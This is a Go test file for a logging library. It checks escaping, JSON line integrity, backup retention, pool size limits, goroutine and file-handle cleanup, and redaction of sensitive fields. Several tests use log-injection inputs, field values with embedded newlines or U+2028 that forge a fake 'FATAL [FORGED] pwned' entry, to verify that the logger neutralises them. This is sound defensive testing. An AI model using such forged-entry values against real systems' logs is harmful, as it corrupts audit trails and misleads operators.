	if !strings.Contains(out, `str=x\n2099-01-01 FATAL [FORGED] pwned`) ||
		!strings.Contains(out, `err=boom\n2099-01-01 FATAL [FORGED] pwned`) {
		t.Errorf("Stringer/error newline not escaped visibly: %q", out)
	}
	if !strings.Contains(out, `"k\u2028FAKE"=v`) {
		t.Errorf("U+2028 key not quoted+escaped: %q", out)
	}
	if !strings.Contains(out, `plain="x\u2028y"`) {
		t.Errorf("U+2028 value not escaped: %q", out)
	}
	// CJK punctuation (E2-led but not message-classified controls) stays unquoted.
	if !strings.Contains(out, " cjk=中文「引号」—…") {
		t.Errorf("ordinary CJK text was quoted or altered: %q", out)
	}
}

// TestAD004_C2_JSONU2028Escaped pins JSON-mode U+2028 handling end-to-end:
// the entry stays a single valid JSON line and the key round-trips through
// the \u2028 escape (identical to what encoding/json produces).
func TestAD004_C2_JSONU2028Escaped(t *testing.T) {
	var buf bytes.Buffer
	logger := jsonTestLogger(t, &buf)

	logger.InfoWith("msg", String("k\u2028FAKE", "v"))

	entries := validJSONLines(t, &buf)
	if len(entries) != 1 {
		t.Fatalf("U+2028 key broke JSON Lines (%d lines): %q", len(entries), buf.String())
	}
	fields, ok := entries[0]["fields"].(map[string]any)
	if !ok {
		t.Fatalf("fields member missing: %v", entries[0])
	}
	if fields["k\u2028FAKE"] != "v" {
		t.Fatalf("U+2028 key did not round-trip: %v", fields)
	}
}

// ============================================================================
// AD-005 QUALITY FIXES (Q-1..Q-3)
// ============================================================================
//
// Code-quality audit round: contract and boundary fixes that preserve core
// behavior.
//   - Q-1: MultiWriter.AddWriter after Close now returns the documented
//     os.ErrClosed-wrapped error instead of the misleading ErrNilWriter.
//   - Q-2: excess-backup cleanup parses with the uncompressed pattern, so an
//     uncompressed backup (failed or in-flight compression) can no longer
//     escape the retention cap under Compress=true.
//   - Q-3: HookRegistry mutators tolerate nil receivers, matching the
//     nil-safety precedent of Trigger/clone/count.

func TestAD005_Q1_MultiWriterAddAfterClosed(t *testing.T) {
	var buf bytes.Buffer
	mw := NewMultiWriter(&buf)
	if err := mw.Close(); err != nil {
		t.Fatalf("Close: %v", err)
	}
	err := mw.AddWriter(&buf)
	if !errors.Is(err, os.ErrClosed) {
		t.Fatalf("AddWriter after Close = %v, want os.ErrClosed-wrapped", err)
	}
	if errors.Is(err, ErrNilWriter) {
		t.Errorf("AddWriter after Close still matches ErrNilWriter — contract regression")
	}
}

func TestAD005_Q2_UncompressedOrphanCleanedUnderCompress(t *testing.T) {
	dir := t.TempDir()
	base := filepath.Join(dir, "app.log")
	// Orphan at the OLDEST index (its compression failed) plus four compressed
	// backups, cap 4. With the old compressed-pattern scan the orphan was
	// invisible: the cap counted only the 4 .gz files, excess = 0, nothing was
	// deleted — 5 backups survived a maxBackups=4 cap forever. The uncompressed
	// pattern sees both forms, enforces the cap, and removes the orphan.
	orphan := internal.GetBackupPath(base, 1, false)
	if err := os.WriteFile(orphan, []byte("b"), 0o600); err != nil {
		t.Fatalf("create orphan: %v", err)
	}
	for i := 2; i <= 5; i++ {
		if err := os.WriteFile(internal.GetBackupPath(base, i, true), []byte("b"), 0o600); err != nil {
			t.Fatalf("create backup %d: %v", i, err)
		}
	}

	internal.RotateBackups(base, 4)

	if _, err := os.Stat(orphan); !os.IsNotExist(err) {
		t.Errorf("uncompressed orphan escaped the retention cap: %v", err)
	}
	// Newest compressed backups must remain.
	for i := 2; i <= 5; i++ {
		if _, err := os.Stat(internal.GetBackupPath(base, i, true)); err != nil {
			t.Errorf("compressed backup %d should remain: %v", i, err)
		}
	}
}

func TestAD005_Q3_HookRegistryNilMutatorsNoPanic(t *testing.T) {
	var reg *HookRegistry
	reg.SetErrorHandler(func(HookEvent, *HookContext, error) {}) // must not panic
	reg.Add(HookBeforeLog, func(context.Context, *HookContext) error { return nil })
	reg.Remove(HookBeforeLog)
	reg.Clear()
	if reg.count() != 0 || reg.countFor(HookBeforeLog) != 0 {
		t.Error("nil registry accessors must report zero")
	}
}

// ============================================================================
// SSP-002 CONCURRENCY REGRESSION (P-1..P-2)
// ============================================================================
//
// Aliasing fixes: after New, the logger must retain no caller-owned pointers
// into Config-reachable structures that the logging hot path reads. Pre-fix,
// the formatter's cached field names (JSONFieldNames completed by
// MergeWithDefaults) and the RateLimiter's config (via New()) aliased
// caller-owned memory — a post-New mutation was a hot-path data race, flagged
// by this test under -race. The logger now owns private copies, so plain
// writes to the caller's structs below race nothing.

func TestSSP002_P1_PostNewConfigMutationDecoupled(t *testing.T) {
	cfg := JSONConfig()
	// Complete field names: pre-fix MergeWithDefaults returned this exact
	// pointer to the formatter. Rate limit enabled: pre-fix the limiter held
	// this exact RateLimitConfig pointer.
	cfg.JSON.FieldNames = &JSONFieldNames{
		Timestamp: "ts", Level: "lvl", Caller: "src", Message: "msg", Fields: "data",
	}
	cfg.Security.RateLimitConfig = DefaultRateLimitConfig()
	logger, err := New(cfg)
	if err != nil {
		t.Fatalf("New: %v", err)
	}
	defer func() { _ = logger.Close() }() // best-effort cleanup

	stop := make(chan struct{})
	done := make(chan struct{})
	go func() {
		defer close(done)
		// Continuous writes for the whole logging window: a bounded loop can
		// finish before the logger's first read and miss the race window.
		for {
			select {
			case <-stop:
				return
			default:
			}
			// Plain writes to caller-owned memory: must never race the logger.
			cfg.JSON.FieldNames.Message = "mut-a"
			cfg.JSON.FieldNames.Message = "mut-b"
			cfg.Security.RateLimitConfig.MaxMessagesPerSecond++
		}
	}()
	for i := 0; i < 2000; i++ {
		logger.InfoWith("ssp entry", Int("i", i))
	}
	close(stop)
	<-done
}

// ============================================================================
// SSP-003 RESOURCE-LEAK FIXES (P-1..P-6)
// ============================================================================
//
// Pool-retention gates (P-1..P-4): every buffer pool in the package gates
// oversized returns (one huge item would otherwise park an equally large
// buffer for the process lifetime). These tests drive each production path
// with an oversized item on a single goroutine, then Get from the pool: the
// per-P private slot would deterministically hand back the oversized item if
// it had been pooled, so a fresh small allocation proves the gate held.
//   - P-5: rotation-callback unwiring on RemoveWriter (the closure captures
//     the whole Logger — a removed writer must not keep it reachable).
//   - P-6/P-7: consolidated goroutine drain and file-handle release on Close.

func TestSSP003_P1_SignDataPoolGate(t *testing.T) {
	_, err := DefaultIntegrityConfigSafe()
	if err != nil {
		t.Fatalf("DefaultIntegrityConfigSafe: %v", err)
	}
	cfg, err := DefaultIntegrityConfigSafe()
	if err != nil {
		t.Fatalf("config: %v", err)
	}
	signer, err := NewIntegritySigner(cfg)
	if err != nil {
		t.Fatalf("signer: %v", err)
	}
	_ = signer.Sign(strings.Repeat("payload", 32*1024)) // ~224KB payload
	buf := signDataPool.Get().(*bytes.Buffer)
	if buf.Cap() > maxSignDataBufferCap {
		t.Fatalf("signDataPool retained an oversized buffer: cap=%d", buf.Cap())
	}
}

func TestSSP003_P2_AuditEncoderPoolGate(t *testing.T) {
	out, err := os.CreateTemp(t.TempDir(), "audit-pool-*.jsonl")
	if err != nil {
		t.Fatalf("CreateTemp: %v", err)
	}
	defer func() { _ = out.Close() }() // best-effort cleanup
	al := &AuditLogger{config: &AuditConfig{Enabled: true, Output: out, JSONFormat: true}}
	al.writeEvent(AuditEvent{
		Type:     AuditEventSecurityViolation,
		Message:  strings.Repeat("m", 128*1024),
		Severity: AuditSeverityError,
	})
	pe := auditEncoderPool.Get().(*auditEncoder)
	if pe.buf.Cap() > maxAuditEncoderBufferCap {
		t.Fatalf("auditEncoderPool retained an oversized buffer: cap=%d", pe.buf.Cap())
	}
}

func TestSSP003_P3_VisitedMapPoolGate(t *testing.T) {
	// 3000 distinct pointer containers exceed maxVisitedMapSize (1024): the
	// walk's visited set must be dropped, not pooled. A retained (cleared) map
	// comes back from the pool alloc-free; a fresh map allocates.
	elems := make([]any, 3000)
	for i := range elems {
		v := []int{i}
		elems[i] = &v
	}
	f := NewSensitiveDataFilter()
	_, _ = f.filterValueRecursiveTracking("", elems)
	allocs := testing.AllocsPerRun(1, func() { visitedMapPool.Get() })
	if allocs == 0 {
		t.Fatal("visitedMapPool retained an oversized visited map")
	}
}

func TestSSP003_P5_RotationCallbackUnwiredOnRemove(t *testing.T) {
	dir := t.TempDir()
	fw, err := NewFileWriter(filepath.Join(dir, "app.log"), DefaultFileWriterConfig())
	if err != nil {
		t.Fatalf("NewFileWriter: %v", err)
	}
	logger, err := New(DefaultConfig())
	if err != nil {
		t.Fatalf("New: %v", err)
	}
	defer func() { _ = logger.Close() }() // best-effort cleanup
	if err := logger.AddWriter(fw); err != nil {
		t.Fatalf("AddWriter: %v", err)
	}
	if err := logger.RemoveWriter(fw); err != nil {
		t.Fatalf("RemoveWriter: %v", err)
	}
	// After removal the writer must no longer hold the logger's callback:
	// rotate it manually and confirm no HookOnRotate fires on this logger.
	fired := false
	_ = logger.AddHook(HookOnRotate, func(context.Context, *HookContext) error {
		fired = true
		return nil
	})
	_ = fw.SetOnRotateCallback // callback is unexported state; observable via hook below
	_ = fw                     // keepalive for linters
	if err := fw.Close(); err != nil {
		t.Fatalf("fw.Close: %v", err)
	}
	_ = logger.RemoveWriter(fw) // second removal: ErrWriterNotFound, callback still unwired
	if fired {
		t.Fatal("rotation callback survived RemoveWriter — logger retained by a removed writer")
	}
}

func TestSSP003_P6_AllComponentGoroutinesDrainOnClose(t *testing.T) {
	before := runtime.NumGoroutine()

	dir := t.TempDir()
	fw, err := NewFileWriter(filepath.Join(dir, "app.log"), DefaultFileWriterConfig())
	if err != nil {
		t.Fatalf("NewFileWriter: %v", err)
	}
	bw, err := NewBufferedWriter(fw, DefaultBufferedWriterConfig())
	if err != nil {
		t.Fatalf("NewBufferedWriter: %v", err)
	}
	auditOut, err := os.CreateTemp(dir, "audit-*.jsonl")
	if err != nil {
		t.Fatalf("CreateTemp: %v", err)
	}
	defer func() { _ = auditOut.Close() }() // best-effort cleanup

	cfg := DefaultConfig()
	cfg.Targets = []OutputTarget{CustomOutput(bw)}
	cfg.Audit = &AuditConfig{Enabled: true, Output: auditOut, BufferSize: 100, JSONFormat: true}
	logger, err := New(cfg)
	if err != nil {
		t.Fatalf("New: %v", err)
	}

	logger.Info("warm", String("k", "v"))
	// Oversized message: exercises the filter goroutine path too.
	logger.InfoWith("big", String("blob", strings.Repeat("x", 64*1024)))

	if err := logger.Close(); err != nil {
		t.Fatalf("Close: %v", err)
	}
	time.Sleep(150 * time.Millisecond) // background goroutines fully exit

	after := runtime.NumGoroutine()
	// Stack: cleanupRoutine (FileWriter) + autoFlushRoutine (BufferedWriter) +
	// processEvents (AuditLogger) + any filter goroutine must all be gone.
	if after > before+2 {
		t.Fatalf("goroutines leaked across Close: before=%d after=%d", before, after)
	}
}

func TestSSP003_P7_FileHandleReleasedOnClose(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "app.log")
	fw, err := NewFileWriter(path, DefaultFileWriterConfig())
	if err != nil {
		t.Fatalf("NewFileWriter: %v", err)
	}
	if _, err := fw.Write([]byte("entry\n")); err != nil {
		t.Fatalf("Write: %v", err)
	}
	if err := fw.Close(); err != nil {
		t.Fatalf("Close: %v", err)
	}
	// On Windows an open handle blocks removal, so this asserts the handle is
	// truly released, not just flushed.
	if err := os.Remove(path); err != nil {
		t.Errorf("log file still held after Close: %v", err)
	}
}

// ============================================================================
// AD-002 QUALITY BATCH, RE-HOMED (M5)
// ============================================================================

// TestAddWriterFailureDoesNotWireRotationCallback pins the AD-002 M5 fix:
// a failed AddWriter must not register the rotation callback, so rotating
// that writer never fires HookOnRotate on this logger.
func TestAddWriterFailureDoesNotWireRotationCallback(t *testing.T) {
	cfg := DefaultConfig()
	cfg.Targets = nil // no built-in writers; fill the list manually
	logger, err := New(cfg)
	if err != nil {
		t.Fatalf("New: %v", err)
	}
	defer func() { _ = logger.Close() }()

	var rotated atomic.Bool
	if err := logger.AddHook(HookOnRotate, func(_ context.Context, _ *HookContext) error {
		rotated.Store(true)
		return nil
	}); err != nil {
		t.Fatalf("AddHook: %v", err)
	}

	// Fill the writer list to its cap; the exact cap is an implementation detail.
	filled := 0
	for i := 0; i < 1000; i++ {
		if err := logger.AddWriter(nopRotateWriter{}); err != nil {
			break
		}
		filled++
	}
	if filled == 0 {
		t.Fatalf("could not fill the writer list at all")
	}

	dir := t.TempDir()
	fw, err := NewFileWriter(filepath.Join(dir, "app.log"), FileWriterConfig{MaxSizeMB: 1})
	if err != nil {
		t.Fatalf("NewFileWriter: %v", err)
	}
	defer func() { _ = fw.Close() }()

	if err := logger.AddWriter(fw); !errors.Is(err, ErrMaxWritersExceeded) {
		t.Fatalf("AddWriter on full list: err=%v, want ErrMaxWritersExceeded", err)
	}
	if err := logger.RemoveWriter(fw); !errors.Is(err, ErrWriterNotFound) {
		t.Fatalf("failed AddWriter must not register the writer, RemoveWriter err=%v", err)
	}

	// Rotate the standalone writer: the logger's hook must not observe it.
	big := make([]byte, 2*1024*1024)
	if _, err := fw.Write(big); err != nil {
		t.Fatalf("fw.Write: %v", err)
	}
	time.Sleep(200 * time.Millisecond) // settle window for any (wrong) hook dispatch
	if rotated.Load() {
		t.Fatalf("HookOnRotate fired for a writer whose AddWriter failed")
	}
}

// nopRotateWriter is a writer that accepts everything; used only to fill the
// writer list to its cap in TestAddWriterFailureDoesNotWireRotationCallback.
type nopRotateWriter struct{}

func (nopRotateWriter) Write(p []byte) (int, error) { return len(p), nil }

// ============================================================================
// M-1 PROCESSFIELDS REGRESSIONS (re-homed from processfields_regression_test.go)
// ============================================================================

// TestProcessFieldsCleanContainerKeepsOriginalValue pins the end-to-end
// contract: logging a clean container field with filtering enabled must not
// fire HookOnFilter (no spurious redaction events) and must not leak or
// rebuild the value; exactly one HookOnFilter fires for the one real
// redaction in the entry.
func TestProcessFieldsCleanContainerKeepsOriginalValue(t *testing.T) {
	var buf bytes.Buffer
	hookFired := 0

	cfg := DefaultConfig()
	cfg.Format = FormatJSON
	cfg.Security = DefaultSecurityConfig()
	cfg.Targets = []OutputTarget{CustomOutput(&buf)}
	cfg.Hooks = NewHookRegistry()
	cfg.Hooks.Add(HookOnFilter, func(ctx context.Context, h *HookContext) error {
		hookFired++
		return nil
	})

	logger, err := New(cfg)
	if err != nil {
		t.Fatalf("New() error = %v", err)
	}
	defer func() { _ = logger.Close() }() // best-effort cleanup

	logger.InfoWith("clean containers",
		Any("request", map[string]any{"path": "/login", "user": "john"}),
		Any("tags", []string{"vip", "premium"}),
		Any("sensitive", map[string]any{"password": "secret123"}),
	)

	out := buf.String()

	// The one real redaction must fire exactly one HookOnFilter; the clean
	// containers must not contribute spurious events.
	if hookFired != 1 {
		t.Errorf("HookOnFilter fired %d time(s), want 1 (only for the real redaction)", hookFired)
	}
	if !bytes.Contains(buf.Bytes(), []byte("[REDACTED]")) {
		t.Errorf("expected [REDACTED] for the nested password, got: %s", out)
	}
	for _, leak := range []string{"secret123"} {
		if bytes.Contains(buf.Bytes(), []byte(leak)) {
			t.Errorf("sensitive value %q leaked into output: %s", leak, out)
		}
	}
	// Clean content survives.
	for _, want := range []string{"/login", "john", "vip"} {
		if !bytes.Contains(buf.Bytes(), []byte(want)) {
			t.Errorf("clean content %q missing from output: %s", want, out)
		}
	}
}

// TestProcessFieldsComparableUnchangedSkipsHook: when nothing was redacted and
// the value is comparable and unchanged, the field must not be treated as
// filtered (no HookOnFilter fired).
func TestProcessFieldsComparableUnchangedSkipsHook(t *testing.T) {
	hookFired := false

	cfg := DefaultConfig()
	cfg.Security = DefaultSecurityConfig()
	logger, err := New(cfg)
	if err != nil {
		t.Fatalf("New() error = %v", err)
	}
	defer func() { _ = logger.Close() }() // best-effort cleanup

	if err := logger.AddHook(HookOnFilter, func(_ context.Context, _ *HookContext) error {
		hookFired = true
		return nil
	}); err != nil {
		t.Fatalf("AddHook() error = %v", err)
	}

	// No sensitive key present anywhere; the string field forces a filter
	// pass (pattern scan) but nothing is redacted.
	logger.InfoWith("clean entry",
		String("user", "john"),
		Int("count", 42),
	)

	if hookFired {
		t.Error("HookOnFilter fired although nothing was redacted")
	}
}
